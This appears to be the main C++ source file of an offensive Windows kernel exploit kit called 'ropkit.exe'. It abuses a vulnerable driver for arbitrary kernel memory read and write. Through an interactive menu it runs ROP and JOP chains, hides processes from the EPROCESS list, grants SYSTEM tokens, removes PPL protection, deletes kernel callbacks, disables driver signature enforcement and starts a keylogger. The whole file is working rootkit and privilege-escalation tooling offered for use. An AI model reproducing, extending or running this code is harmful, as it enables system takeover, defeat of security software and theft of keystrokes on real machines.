#include <iostream>
#include <string>
#include "global.h"
using namespace std;
void displayhelp();
Kit* ExploitKit = nullptr;

int main(int argc, char** argv) {
    VulnerableDriver driver;
    ExploitKit = new Kit();
    ExploitKit->driver = new VulnerableDriver();

    kerneloffsets offsets = { 0 };

    driver.EnablePrimitives();

    bool interactive = (argc < 2);

    if (!ExploitKit->InitBase()) {
        printf("offsets init failed, likely missing the attached dlls.\n");
        return 1;
    }
    string s1, s2, s3;
    char* fake_argv[4];



    displayhelp();


    do {
        if (interactive) {
  //simple interactive swich bc in lazy lol
            cin >> s1;  //i know, i know, it handles pointers good tho
            if (s1 == "write") {
                cin >> s2 >> s3;
                argc = 4;
            }
            else if (s1 == "read" || s1 == "hide" || s1 == "upgrade" || s1 == "upaddr" || s1 == "unhide") {
                cin >> s2;
                argc = 3;
            }
            else {
                argc = 2; //everything else. 
            }
            fake_argv[1] = (char*)s1.c_str();
            fake_argv[2] = (char*)s2.c_str();
            fake_argv[3] = (char*)s3.c_str();
            argv = fake_argv;
        }



        UINT64 eprocesslocation = driver.GetEPROCESS();
        if (eprocesslocation == 0)
        {
            printf("Need to run as admin, you do not provide an EPROCESS struct. Finding struct now.\n");
            eprocesslocation = admineprocess(driver, offsets);
        }




        string mode = argv[1];
        if (mode == "dummy") {
            printf("Entering rop chain creation, spawning dummy thread.\n");
            HANDLE getthreadHandle = createdummyThread();
            initoffset(driver, offsets, 1); //if someone ever makes this faster make sure u add sleep (1000) here so the thread can suspend

            DWORD tid = GetThreadId(getthreadHandle);
            if (getthreadHandle == (HANDLE)-1)
            {
                printf("[-] Error! Couldn't create the \"dummy thread\". Error: 0x%lx\n", GetLastError());
                return 1;
            }
            printf("[+] Created the \"dummy thread\"!\n");


            UINT64 tidaddr = tidfinder(driver, tid, offsets);
            printf("tid found: %llx\n", tidaddr);

            UINT64 stackbase = stackbasefinder(driver, tidaddr, offsets);
            printf("stack base of thread: %llx\n", stackbase);

            UINT64 ntobase = offsets.NTOSKRNLbase;
            printf("nroskrnlbase: %llx\n", ntobase);

            UINT64 targetret = targetretaddress(driver, stackbase, ntobase, offsets);
            printf("target return address to overwrite: %llx\n", targetret);

            ropreturn(driver, ntobase, targetret, (UINT64)getthreadHandle, offsets);
            ResumeThread(getthreadHandle);
            printf("thread ended and it worked :) \n");
        }

        else if (mode == "hide" && argc == 3) {
            int pid = stoi(argv[2]);
            printf("[+] If you are going to upgrade token, ensure you use upaddr with the following address.\n");
            UINT64 eprocess = getprocessbypid(driver, pid, offsets); //token here too
            printf("patch by running: .\\ropkit.exe unhide %llx\n", eprocess);
            printf("or upgrade the same pid by running .\\ropkit.exe upaddr %llx\n", eprocess);
            hideprocessbypid(driver, pid, offsets); //token here too
        }


        else if (mode == "unhide" && argc == 3) {
            UINT64 addr = stoull(argv[2], nullptr, 16);
            unhidebyaddr(driver, addr, offsets);
            printf("patched! \n");
        }

        else if (mode == "upgrade" && argc == 3) {
            int pid = stoi(argv[2]);
            tokenupgrader(driver, pid, offsets);
            return 0;
        }

        else if (mode == "upaddr" && argc == 3) {
            UINT64 addr = stoull(argv[2], nullptr, 16);
            tokenupgradebyaddr(driver, addr, offsets);
            return 0;
        }

        else if (mode == "read") {
            uint64_t addr = stoull(argv[2], nullptr, 16);
            uint8_t buf[64] = { 0 };
            driver.Read((UINT64*)&buf, addr, sizeof(buf));
            for (int i = 0; i < 64; i++) {
                printf("%02X ", buf[i]);
                if ((i + 1) % 16 == 0) printf("\n");
            }
        }

        else if (mode == "write" && argc == 4) {
            UINT64 addr = stoull(argv[2], nullptr, 16);
            UINT64 val = stoull(argv[3], nullptr, 16);
            driver.Write(addr, val);
            printf("[+] Wrote %llx to %llx\n", val, addr);
        }
        else if (mode == "ppl") {
            UINT64 pid = stoi(argv[2]);
            removeppl(driver, pid, offsets);
        }
        else if (mode == "freeze") {
            UINT64 pid = stoi(argv[2]);
            FreezeProcess(driver, pid, offsets);
        }
        else if (mode == "unfreeze") {
            UINT64 pid = stoi(argv[2]);
            UnfreezeProcess(driver, pid, offsets);
        }
        else if (mode == "jop") { //this one spawns a zombie process, so i need this. dont do this on a network drive!
            argv[1] = (char*)"bot";
            driver.CleanUp();
            _execv(argv[0], argv);
        }
        else if (mode == "bot") {
            DWORD pid = stoi(argv[2]);
            UINT64 eprocess = getprocessbypid(driver, pid, offsets);
            setupjop(driver, offsets, eprocess);
        }
        else if (mode == "key") {
            RunHardwareDkomMonitor(driver, offsets);
        }
        else if (mode == "callback") {
            removecallback(driver, offsets);
        }
        else if (mode == "dse") {
            initoffset(driver, offsets, 0); //loads necessary offsets for this one, it lags so i seperated this --this was a lot of effort lol
            DisableDSE(driver, offsets);
        }
        else if (mode == "exit") {
            driver.CleanUp();
            std:exit(0);
        }
        else if (mode == "help") {
            displayhelp();
        }
    } while (interactive);

    driver.CleanUp();
    return 0;
}

void displayhelp() {
    printf("Call like so: ropkit.exe mode value. Call with no information to go to interactive mode:\n");
    printf("############################################################\n\n\n");
    printf(" dummy. Calls the rop chain in firstrop.cpp\n");
    printf(" hide pid. Removes your process from EPROCESS linkded list. \n");
    printf(" unhide pid. will fix a process hidden before. need to this before you end this process.\n");
    printf(" upgrade pid. gives u system token\n");
    printf(" upaddr address. gives u system token. req if you already hid the process. Take the token printed after hiding. \n");
    printf(" ppl pid. removes ppl and all protection from a process\n");
    printf(" freeze pid. Executes a syscall via remapping to freeze a pid.\n");
    printf(" unfreeze pid. Executes a syscall via remapping to unfreeze a pid.\n");
    printf(" jop pid. Executes a jop chain to freeze a pid. Can be edited in jop.cpp. This will crash this process.  \n");
    printf(" bot pid. Intended to be called by jop so your current process does not end. But if jop isn't working, use this. \n");
    printf(" key. Starts keylogg monitoring. Works on proxmox keyboard, not sure about usb?  \n");
    printf(" callback. Deletes kernel callbacks.   \n");
    printf(" dse. Disabled driver signing enforecement. \n");
    printf(" read address. reads an address. \n");
    printf(" write address value. what do u think.\n");
    printf(" exit. Exits, required for interactive mode if your exploit requires cleanup.\n ");
    printf(" help. Displays this message. \n");
    printf("\n\n############################################################\n");
}